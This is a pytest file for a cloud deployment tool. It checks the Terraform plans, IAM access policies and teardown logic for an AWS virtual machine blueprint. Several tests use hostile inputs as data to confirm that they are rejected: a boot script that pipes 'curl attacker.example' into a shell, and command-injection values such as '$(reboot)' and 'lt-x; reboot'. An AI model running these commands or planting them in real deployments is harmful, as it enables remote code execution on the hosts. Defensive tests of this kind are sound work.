"""The virtual machine blueprint, from compiled proposal to apply scope and teardown.

The fixtures are a real Terraform 1.14.7 / AWS provider 5.100.0 plan of the
compiled blueprint (a local replay of the hosted plan runner).
"""

from __future__ import annotations

import base64
import json
from copy import deepcopy
from pathlib import Path

import pytest
from botocore.exceptions import ClientError
from davdeploy.generated_deployment_contract import GeneratedDeploymentProposal
from davdeploy.generated_plan_vm_policy import (
    EDGE_ADDRESS,
    INSTANCE_ADDRESS,
    TEMPLATE_ADDRESS,
    check_vm_blueprint,
    vm_blueprint_shape_valid,
)
from davdeploy.nova_apply_access import (
    BlueprintApplyScope,
    NovaApplyAccessPolicyError,
    build_nova_apply_access_policy,
    build_nova_apply_vm_policy,
    proposal_blueprint_flags,
    vm_simulation_targets,
)
from davdeploy.nova_container_image_push import container_image_push_block, vm_user_data_block
from davdeploy.nova_teardown import (
    NovaTeardownError,
    blueprint_resources,
    verify_blueprint_teardown,
)
from davdeploy.nova_vm_blueprint import VM_ADDRESSES, vm_launch, vm_user_data

FIXTURES = Path(__file__).parent / "fixtures" / "vm-web-service"
ACCOUNT = "654654474502"
SUFFIX = "c17534630b5dfcafebe9"
CONNECTION = "3964addb-9f00-4c87-b829-2c3cd3b0b48c"
ROLE = f"arn:aws:iam::{ACCOUNT}:role/davdeployNovaApply-{CONNECTION}"


def plan() -> dict:
    return json.loads((FIXTURES / "plan.json").read_text())


def proposal() -> GeneratedDeploymentProposal:
    return GeneratedDeploymentProposal.model_validate_json((FIXTURES / "proposal.json").read_text())


def resources(document: dict) -> tuple[dict, ...]:
    return tuple(document["planned_values"]["root_module"]["resources"])


def tag(document: dict) -> str:
    vpc = next(item for item in resources(document) if item["address"] == "aws_vpc.vm_vpc")
    return vpc["values"]["tags"]["DavDeployProject"]


def _configuration(value: GeneratedDeploymentProposal) -> dict:
    block = container_image_push_block(value)
    assert block is not None
    return {"resource": {"terraform_data": {"container_image_push": block[0]}}}


def _check(document: dict, value: GeneratedDeploymentProposal | None = None):
    value = value or proposal()
    return check_vm_blueprint(document, resources(document), region="us-east-1", proposal=value,
                              trusted_configuration=_configuration(value))


def _change(document: dict, address: str) -> dict:
    return next(item for item in document["resource_changes"] if item["address"] == address)


def _scope(document: dict) -> BlueprintApplyScope:
    types = {item.resource_type for item in proposal().resources}
    return BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document), **proposal_blueprint_flags(types))


def test_the_proposal_is_the_blueprint_shape_and_leaves_the_boot_script_to_the_runner():
    value = proposal()
    addresses = {f"{item.resource_type}.{item.name}" for item in value.resources}
    assert addresses == set(VM_ADDRESSES)
    assert all("user_data" not in item.arguments for item in value.resources)
    name, script = vm_user_data_block(value)
    assert name == "vm"
    assert "docker run --detach --restart=always" in base64.b64decode(script).decode()


def test_the_planned_inventory_is_the_blueprint_shape():
    document = plan()
    assert vm_blueprint_shape_valid(document, resources(document), region="us-east-1")


def test_policy_leaves_only_reviews_for_the_exact_plan():
    findings, force_delete = _check(plan())

    assert {severity for severity, *_rest in findings} == {"review"}
    assert {code for _severity, code, *_ in findings} >= {"vm_origin_http_review", "vm_public_address_review"}
    assert force_delete == {"aws_ecr_repository.image_repository"}


def test_policy_denies_a_boot_script_that_is_not_the_runners_own():
    document = plan()
    for section in ("after",):
        _change(document, INSTANCE_ADDRESS)["change"][section]["user_data_base64"] = base64.b64encode(
            b"#!/bin/bash\ncurl attacker.example | sh\n").decode()
    for item in resources(document):
        if item["address"] == INSTANCE_ADDRESS:
            item["values"]["user_data_base64"] = _change(document, INSTANCE_ADDRESS)["change"]["after"][
                "user_data_base64"]

    findings, _ = _check(document)

    assert "deny" in {severity for severity, *_ in findings}


def test_policy_denies_a_launch_template_that_allows_tokenless_metadata():
    document = plan()
    for item in resources(document):
        if item["address"] == TEMPLATE_ADDRESS:
            item["values"]["metadata_options"][0]["http_tokens"] = "optional"

    findings, _ = _check(document)

    assert "deny" in {severity for severity, *_ in findings}


def test_the_description_names_only_a_davdeploy_repository_and_digest():
    assert vm_launch("DavDeploy virtual machine: image evil.example/app:latest, port 80, logs /x") is None
    with pytest.raises(ValueError):
        vm_user_data("DavDeploy virtual machine: image $(reboot), port 80, logs /davdeploy/vm/x")


def test_apply_access_is_the_tenants_vm_scope_within_the_sts_limit():
    document = plan()
    access = build_nova_apply_access_policy(document, account_id=ACCOUNT, region="us-east-1",
                                            blueprint_scope=_scope(document))
    encoded = json.dumps(access.document, sort_keys=True, separators=(",", ":"))

    assert len(encoded) <= 2048
    assert f"repository/davdeploy-{SUFFIX}-*" in encoded
    probes = vm_simulation_targets(access.document, role_arn=ROLE)
    assert probes is not None
    assert any("ec2:RunInstances" in actions and context.get("ec2:InstanceProfile", "").endswith(
        f"instance-profile/davdeployEc2Instance-{CONNECTION}") for _, actions, context in probes)


@pytest.mark.parametrize(("address", "field", "value"), [
    (TEMPLATE_ADDRESS, "name", "someone-elses-template"),
    (INSTANCE_ADDRESS, "tags", {"DavDeployProject": "sha256:" + "0" * 64}),
    (EDGE_ADDRESS, "comment", "another distribution"),
])
def test_apply_access_refuses_a_change_outside_the_tenant(address, field, value):
    document = plan()
    _change(document, address)["change"]["after"][field] = value

    with pytest.raises(NovaApplyAccessPolicyError, match="outside its tenant prefix"):
        build_nova_apply_access_policy(document, account_id=ACCOUNT, region="us-east-1",
                                       blueprint_scope=_scope(document))


def test_apply_access_refuses_a_vm_plan_mixed_with_another_blueprint():
    document = plan()
    scope = BlueprintApplyScope(name_suffix=SUFFIX, project_tag=tag(document), container=True)

    with pytest.raises(NovaApplyAccessPolicyError):
        build_nova_apply_access_policy(document, account_id=ACCOUNT, region="us-east-1", blueprint_scope=scope)


def test_the_vm_ceiling_launches_only_tagged_instances_with_the_stacks_profile_and_no_key():
    ceiling = build_nova_apply_vm_policy(ROLE)
    denies = [item for item in ceiling["Statement"] if item["Effect"] == "Deny"]
    assert any(item.get("Resource") == "arn:aws:ec2:*:*:key-pair/*" and "Condition" not in item for item in denies)
    assert any((item.get("Condition") or {}).get("StringNotEquals", {}).get("ec2:InstanceProfile")
               == f"arn:aws:iam::{ACCOUNT}:instance-profile/davdeployEc2Instance-{CONNECTION}" for item in denies)
    pass_role = next(item for item in ceiling["Statement"] if item.get("Action") == "iam:PassRole")
    assert pass_role["Resource"] == f"arn:aws:iam::{ACCOUNT}:role/davdeployEc2Instance-{CONNECTION}"
    assert pass_role["Condition"] == {"StringEquals": {"iam:PassedToService": "ec2.amazonaws.com"}}


def _applied_state() -> dict:
    """The planned values with the identifiers AWS assigns on create."""
    ids = {"aws_vpc.vm_vpc": "vpc-0a1b2c3d4e5f60718", "aws_subnet.vm_subnet": "subnet-0a1b2c3d4e5f60718",
           "aws_internet_gateway.vm_gateway": "igw-0a1b2c3d4e5f60718",
           "aws_route_table.vm_routes": "rtb-0a1b2c3d4e5f60718",
           "aws_security_group.vm_firewall": "sg-0a1b2c3d4e5f60718",
           TEMPLATE_ADDRESS: "lt-0a1b2c3d4e5f60718", INSTANCE_ADDRESS: "i-0a1b2c3d4e5f60718",
           EDGE_ADDRESS: "E2ABCDEFGHIJKL"}
    state_resources = []
    for item in deepcopy(resources(plan())):
        values = item["values"]
        if item["address"] in ids:
            values["id"] = ids[item["address"]]
        values["tags_all"] = values.get("tags") or {}
        state_resources.append({**item, "mode": "managed", "values": values})
    return {"values": {"root_module": {"resources": state_resources}}}


def test_teardown_records_the_instance_template_logs_and_distribution():
    recorded = blueprint_resources(_applied_state(), account_id=ACCOUNT, name_suffix=SUFFIX)

    assert recorded.vm_instances == ("i-0a1b2c3d4e5f60718",)
    assert recorded.launch_templates == ("lt-0a1b2c3d4e5f60718",)
    assert recorded.distributions == ("E2ABCDEFGHIJKL",)
    assert recorded.log_groups == (f"/davdeploy/vm/davdeploy-{SUFFIX}",)


def test_teardown_refuses_an_instance_without_the_management_tag():
    state = _applied_state()
    instance = next(item for item in state["values"]["root_module"]["resources"]
                    if item["address"] == INSTANCE_ADDRESS)
    instance["values"]["tags_all"] = instance["values"]["tags"] = {}

    with pytest.raises(NovaTeardownError):
        blueprint_resources(state, account_id=ACCOUNT, name_suffix=SUFFIX)


class _Ec2:
    def __init__(self, instance_state: str):
        self.instance_state = instance_state

    def describe_instances(self, *, InstanceIds):
        return {"Reservations": [{"Instances": [{"InstanceId": InstanceIds[0],
                                                 "State": {"Name": self.instance_state}}]}]}

    def describe_launch_templates(self, *, LaunchTemplateIds):
        raise ClientError({"Error": {"Code": "InvalidLaunchTemplateId.NotFound"}}, "DescribeLaunchTemplates")


@pytest.mark.parametrize(("instance_state", "status"), [
    ("terminated", "DESTROYED_VERIFIED"), ("shutting-down", "TEARDOWN_INCOMPLETE"),
])
def test_a_terminated_instance_counts_as_gone(instance_state, status):
    from davdeploy.nova_teardown import BlueprintResources

    recorded = BlueprintResources(tables=(), buckets=(), queues=(), functions=(), roles=(),
                                  vm_instances=("i-0a1b2c3d4e5f60718",), launch_templates=("lt-0a1b2c3d4e5f60718",))
    result = verify_blueprint_teardown(recorded, dynamodb=None, s3=None, sqs=None, lambda_client=None, iam=None,
                                       expected_bucket_owner=ACCOUNT, ec2=_Ec2(instance_state))

    assert result["status"] == status


def test_only_a_plan_with_an_instance_reads_instances_and_launch_templates():
    from davdeploy.nova_plan_access import PLAN_VM_METADATA_ACTIONS, build_nova_plan_access_policy

    value = proposal()
    session = json.dumps(build_nova_plan_access_policy(value, account_id=ACCOUNT, region="us-east-1").document)
    container = GeneratedDeploymentProposal.model_validate_json(
        (FIXTURES.parent / "container-web-service" / "proposal.json").read_text())
    other = json.dumps(build_nova_plan_access_policy(container, account_id=ACCOUNT, region="us-east-1").document)

    assert "ec2:DescribeInstances" in session and "/davdeploy-c17534630b5dfcafebe9-app" in session
    assert not any(action in other for action in PLAN_VM_METADATA_ACTIONS)


def test_plan_preparation_accepts_the_vms_container_image_and_nothing_else():
    """A hosted VM plan was rejected: "source artifact was supplied without a Lambda proposal"."""
    from types import SimpleNamespace

    from davdeploy.service import _validate_nova_blueprint_result

    value = proposal()
    receipt = {"artifact_kind": "container-image"}
    generated = SimpleNamespace(proposal=value)
    with pytest.MonkeyPatch.context() as patch:
        patch.setattr("davdeploy.service.is_container_receipt", lambda item: item is receipt)
        accepted, packaged = _validate_nova_blueprint_result(
            generated, revision_id=value.source_revision, region="us-east-1",
            source_artifact_document={"receipt": receipt}, source_artifact_content=None,
        )
        assert accepted is value and packaged is True
        with pytest.raises(ValueError, match="requires its verified container image"):
            _validate_nova_blueprint_result(generated, revision_id=value.source_revision, region="us-east-1",
                                            source_artifact_document=None, source_artifact_content=None)


def test_the_vm_push_waits_for_its_new_launch_template():
    """A hosted launch 6 s after the template's creation was denied: its tags were not yet visible."""
    block, waiters = container_image_push_block(proposal())

    assert "aws_launch_template.vm_template" in block["depends_on"]
    assert block["provisioner"][0]["local-exec"]["command"].endswith(" ${aws_launch_template.vm_template.id}")
    assert waiters == (("aws_instance", "vm"),)


class _DryRunEc2:
    def __init__(self, codes):
        self.codes, self.calls = list(codes), 0

    def run_instances(self, **kwargs):
        assert kwargs["DryRun"] is True and kwargs["LaunchTemplate"]["Version"] == "$Latest"
        self.calls += 1
        raise ClientError({"Error": {"Code": self.codes.pop(0)}}, "RunInstances")


@pytest.mark.parametrize(("codes", "authorized", "calls"), [
    (["UnauthorizedOperation", "UnauthorizedOperation", "DryRunOperation"], True, 3),
    (["DryRunOperation"], True, 1),
    (["InvalidParameterValue"], False, 1),
])
def test_waiting_for_launch_authorization(codes, authorized, calls):
    from davdeploy.container_image_archive import wait_until_launch_is_authorized

    ec2 = _DryRunEc2(codes)
    assert wait_until_launch_is_authorized(ec2, "lt-03e22f93fb15629d8", sleep=lambda _s: None) is authorized
    assert ec2.calls == calls


def test_waiting_for_launch_authorization_gives_up_at_its_deadline():
    from davdeploy.container_image_archive import (
        LAUNCH_SETTLE_SECONDS,
        wait_until_launch_is_authorized,
    )

    clock = iter(range(0, 10 * LAUNCH_SETTLE_SECONDS, 60))
    ec2 = _DryRunEc2(["UnauthorizedOperation"] * 100)
    assert wait_until_launch_is_authorized(ec2, "lt-03e22f93fb15629d8", sleep=lambda _s: None,
                                           monotonic=lambda: next(clock)) is False
    with pytest.raises(Exception, match="launch template ID is invalid"):
        wait_until_launch_is_authorized(ec2, "lt-x; reboot")


def test_a_refreshed_template_reports_its_unset_ipv6_metadata_endpoint_as_empty():
    """A hosted replan after a partial apply was denied: the refreshed template had http_protocol_ipv6 ""."""
    document = plan()
    for item in resources(document):
        if item["address"] == TEMPLATE_ADDRESS:
            item["values"]["metadata_options"][0]["http_protocol_ipv6"] = ""

    findings, _ = _check(document)
    assert {severity for severity, *_ in findings} == {"review"}

    for item in resources(document):
        if item["address"] == TEMPLATE_ADDRESS:
            item["values"]["metadata_options"][0]["http_protocol_ipv6"] = "enabled"
    findings, _ = _check(document)
    assert "deny" in {severity for severity, *_ in findings}


def test_a_launch_needs_no_request_tags_for_its_template_subnet_or_group():
    """EC2 gives a launch no request tags for its template; a deny on them refused every hosted launch."""
    ceiling = build_nova_apply_vm_policy(ROLE)
    for statement in ceiling["Statement"]:
        resources = statement.get("Resource")
        resources = [resources] if isinstance(resources, str) else resources
        actions = statement.get("Action")
        actions = [actions] if isinstance(actions, str) else actions
        if statement["Effect"] == "Deny" and "ec2:RunInstances" in actions and any(
                kind in arn for arn in resources for kind in ("launch-template", "subnet", "security-group")):
            assert "aws:RequestTag/DavDeployProject" not in json.dumps(statement.get("Condition"))

    document = plan()
    access = build_nova_apply_access_policy(document, account_id=ACCOUNT, region="us-east-1",
                                            blueprint_scope=_scope(document))
    launch = [context for resource, actions, context in vm_simulation_targets(access.document, role_arn=ROLE)
              if "ec2:RunInstances" in actions and ":launch-template/" in resource]
    assert launch and all(not any(key.startswith("aws:RequestTag/") for key in context) for context in launch)


def test_ec2_may_use_the_managed_ebs_key_for_the_root_volume_and_nothing_else():
    """A hosted launch terminated with InvalidKMSKey.InvalidState: the ceiling denied the EBS key's use."""
    from davdeploy.nova_apply_access import (
        EBS_KEY_ACTIONS,
        EBS_MANAGED_KEY_ALIAS,
        build_nova_apply_role_policy,
    )

    ceiling = build_nova_apply_vm_policy(ROLE)
    keys = [statement for statement in ceiling["Statement"]
            if statement["Effect"] == "Allow" and set(EBS_KEY_ACTIONS) <= set(statement["Action"])]
    assert len(keys) == 1
    assert keys[0]["Condition"] == {"StringLike": {"kms:ViaService": "ec2.*.amazonaws.com"},
                                    "ForAnyValue:StringEquals": {"kms:ResourceAliases": EBS_MANAGED_KEY_ALIAS}}
    guard = next(statement for statement in build_nova_apply_role_policy(ROLE)["Statement"]
                 if statement["Effect"] == "Deny" and statement.get("Resource") == "*" and "acm:*" in
                 statement.get("NotAction", []))
    assert {"kms:GenerateDataKey*", "kms:ReEncrypt*"} <= set(guard["NotAction"])

    document = plan()
    access = build_nova_apply_access_policy(document, account_id=ACCOUNT, region="us-east-1",
                                            blueprint_scope=_scope(document))
    probes = [context for resource, actions, context in vm_simulation_targets(access.document, role_arn=ROLE)
              if actions == EBS_KEY_ACTIONS]
    assert probes == [{"kms:ViaService": "ec2.us-east-1.amazonaws.com", "kms:ResourceAliases": [EBS_MANAGED_KEY_ALIAS]}]


def test_the_plan_role_can_read_a_live_instances_launch_template_tag():
    """A hosted teardown plan failed: refreshing the live instance calls ec2:DescribeTags."""
    from pathlib import Path

    from davdeploy.nova_plan_access import PLAN_VM_METADATA_ACTIONS

    assert "ec2:DescribeTags" in PLAN_VM_METADATA_ACTIONS
    template = (Path(__file__).resolve().parents[1]
                / "infrastructure/cloudformation/customer-discovery-role.yaml").read_text()
    assert template.count("- ec2:DescribeTags") == 2
